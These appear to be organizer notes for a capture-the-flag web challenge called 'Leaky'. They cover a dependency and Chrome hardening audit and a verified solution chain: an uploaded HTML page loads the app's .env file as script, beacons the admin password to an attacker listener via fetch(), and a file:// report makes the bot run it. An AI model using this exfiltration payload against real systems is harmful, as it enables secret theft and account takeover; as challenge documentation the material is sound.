# Leaky — organizer notes

This challenge predates this event (built for a prior competition, flag
format updated here). It was not redesigned — only the dependency/image layer
was hardened and the flag swapped. Everything in `src/main.py`,
`src/bot.py`, and the templates is untouched application logic.

## Dependency / CVE audit (2026-12-18)

Before reusing an older challenge, the concern is libraries that have picked
up disclosed CVEs since it was last built, opening an *unintended* solve path
(or an outright DoS/RCE against the infra). Checked against live advisories
at pin time:

- **Starlette "BadHost" (CVE-2026-48710, CISA KEV)** — Host-header-based
  `request.url` reconstruction enabling auth bypass in Starlette ≤ 1.0.0,
  fixed in 1.0.1. `src/main.py` doesn't use `request.url`/`request.base_url`
  for any auth decision (verified by grep), so this app's logic was never
  exposed to it either way — but pin is well past the fix (1.10.0) regardless.
- **python-multipart DoS family** (CVE-2026-42561, CVE-2026-40347,
  CVE-2026-149228 — the last one patched **2026-12-17**, literally the day
  before this audit — and CVE-2026-154331). All fixed by 0.0.35. File upload
  (`UploadFile`) is a core feature here, so this one actually mattered.
  Pinned to **0.0.36**.
- **Jinja2** — the 2026 CVEs found are all third-party apps passing
  user-controlled strings into an *unsandboxed* `Template()` call (SSTI).
  This app only uses `Jinja2Templates` rendering fixed template files with
  variables (autoescaped by default); grepped all four templates for `|safe`
  / `autoescape` overrides — none exist. Not applicable here.
- **Selenium/ChromeDriver RCE (CVE-2026-8000)** — affects Chrome < 148.0.7778.96.
  Irrelevant once Chrome itself is current (see below).

Pinned versions (`src/requirements.txt`), resolved and verified at audit time:
`fastapi[standard]==0.168.3`, `starlette` (transitive) `1.10.0`,
`pydantic==2.14.4`, `python-dotenv==1.2.4`, `selenium==4.55.0`,
`jinja2==3.1.6`, `python-multipart==0.0.36`. **Re-run this audit before
reusing the challenge again** — these are snapshots, not permanent.

## Chrome: the actual unintended-solve risk

The original Dockerfile installed Chrome via `apk add chromium
chromium-chromedriver` (Alpine). At audit time Alpine's package was
**159.0.8154.58** (Google's Dec 8 2026 stable release), but Google had
already shipped **159.0.8154.107/.108** on Dec 15 with 236 additional fixes,
**22 of them critical** — some of the "visit a malicious page and get code
execution" class. Since this bot's entire job is pointing a real browser at
attacker-supplied URLs, running it a week behind upstream security fixes is a
genuine unintended-RCE-in-the-infra risk, not just theoretical hardening.

Distro-packaged Chromium reliably lags Google's own release cadence by
several days to a week (packaging/QA pipeline). Fix: **`src/Dockerfile`now
installs `google-chrome-stable` directly from Google's own apt repo**
instead. `bot.py` calls `webdriver.Chrome(options=options)` with no explicit
driver path, so Selenium's built-in Selenium Manager (bundled since
selenium 4.6, and we're on 4.55) auto-detects the installed browser and
fetches the exact matching chromedriver on first use — zero code changes
needed in `bot.py`.

**Build gotcha, in case anyone touches this Dockerfile again:**
`google-chrome-stable` has a *runtime* `Depends` on both `wget` and `gnupg`
(used by its own cron-based auto-update checker). The original Dockerfile
pattern of `apt-get install wget gnupg ... && apt-get purge -y --auto-remove
wget gnupg` to clean up build tools **silently removes Chrome along with
them** — verified three different ways (plain `--auto-remove`, `apt-mark
manual` + `--auto-remove`, plain `purge` without `--auto-remove` on just one
of the two packages) and all three cascaded into removing
`google-chrome-stable`. The fix is simply to **not purge wget/gnupg at all**
— they're small, and fighting apt's dependency resolver here isn't worth it.

Verified the final image: `google-chrome --version` → `159.0.8154.112`,
confirmed via a full upload → report → bot-launches-Chrome → exfil run (see
below) that Selenium Manager's runtime chromedriver fetch works with no
further changes.

## Verified intended solution

Confirmed by actually running the exploit against a locally built container,
not just read from an old writeup (the prior notes describing an nginx-served
`.env` were stale — this exact codebase has no static mount or route that
serves `/.env` over plain HTTP; `GET /.env` 404s. The real mechanism is the
`file://` scheme, which is a different code path entirely):

1. Log in as any seeded non-admin user, e.g. `osorin` / `TyQg9X6rMu` — visible
   directly in the handed-out `src/main.py`. This is white-box, so there's no
   credential distribution step at all; only `admin`'s password is actually
   secret.
2. Upload:
   ```html
   <script src="../.env"></script>
   <script>
     fetch("http://<listener>/leak?pw=" + ADMIN_PASSWORD);
   </script>
   ```
   via `POST /upload` (multipart, filename matching `[A-Za-z0-9]+\.html`,
   ASCII only — both satisfied trivially).
3. `POST /report` with
   `{"path": "file:///opt/app/uploads/<returned-filename>.html"}`.
   `report_page` only checks `report_url.endswith(".html")` after stripping
   query/fragment — it never restricts `scheme`, so `file://` sails through
   `urlparse`/`urlunparse` untouched.
4. `bot.py`'s `visit()` runs `driver.get(file_url)` in the *same container*
   as the app (imported in-process via `from bot import visit`, not a
   separate service) — so `/opt/app/uploads/<uuid>.html` is a real path on
   the bot's own filesystem. `<script src="../.env">`, relative to that
   file's on-disk location, resolves to the real `/opt/app/.env`. Chrome
   loads it as a subresource and executes it as JS — this is *not* blocked by
   Chrome's `file://`-to-`file://` AJAX restriction, because plain
   `<script src>` tag loading was never part of that restriction (it only
   gates `fetch()`/`XMLHttpRequest`). `ADMIN_PASSWORD="<32 random chars>"` is
   already valid JavaScript, so it becomes a readable global.
5. The second `<script>` beacons that value out via `fetch()` to an
   attacker-controlled `http://` listener. Outbound `fetch()` from a
   `file://` page to a remote origin is unrestricted (only
   `file://`-to-`file://` is gated) — confirmed empirically, this is the step
   that actually gets data off the box.
6. `GET /admin/flag` with HTTP Basic Auth as `admin:<leaked password>`.

Ran this exact chain against a freshly built image and got the real flag
back — see `solve.py`'s `[+] FLAG: ...` output. The leaked password matched
the container's actual generated `.env` value exactly.

### Running the reference solver locally

`solve.py`'s exfil listener needs to be reachable *from the container*.
`src/docker-compose.yaml` maps `host.docker.internal` to the host gateway for
exactly this; without it (e.g. a bare `docker run`), add
`--add-host=host.docker.internal:host-gateway` or the callback will hang and
time out. Against a genuinely remote deployment, `--exfil-host` needs to
point at something the *target's* network can actually reach (a VPS you
control, an ngrok tunnel, etc.) — `host.docker.internal` only resolves when
solver and target share a Docker host, which is only true for local/CI
testing.

```bash
pip install requests
python3 writeup/solve.py --connection-info localhost:4242 \
    --username osorin --password TyQg9X6rMu
```

## Things verified during prep (so they don't need re-checking blindly)

- `GET /.env`, `GET /uploads/.env`, `GET /uploads/../.env` (literal and
  percent-encoded) all 404 over plain HTTP — confirms the old nginx-era notes
  don't apply, and rules out a trivial non-bot solve.
- All four templates use default Jinja2 autoescaping; no `|safe` filters
  anywhere, so there's no secondary stored-XSS path through the app's own
  rendered pages (username/filename reflection is safe).
- The final image was rebuilt from the moved `src/` directory and the full
  exploit chain re-run against it — the file move didn't change any relative
  paths (Dockerfile context, `COPY . /opt/app/`, `upload_dir = Path("./uploads")`
  are all relative and unaffected).
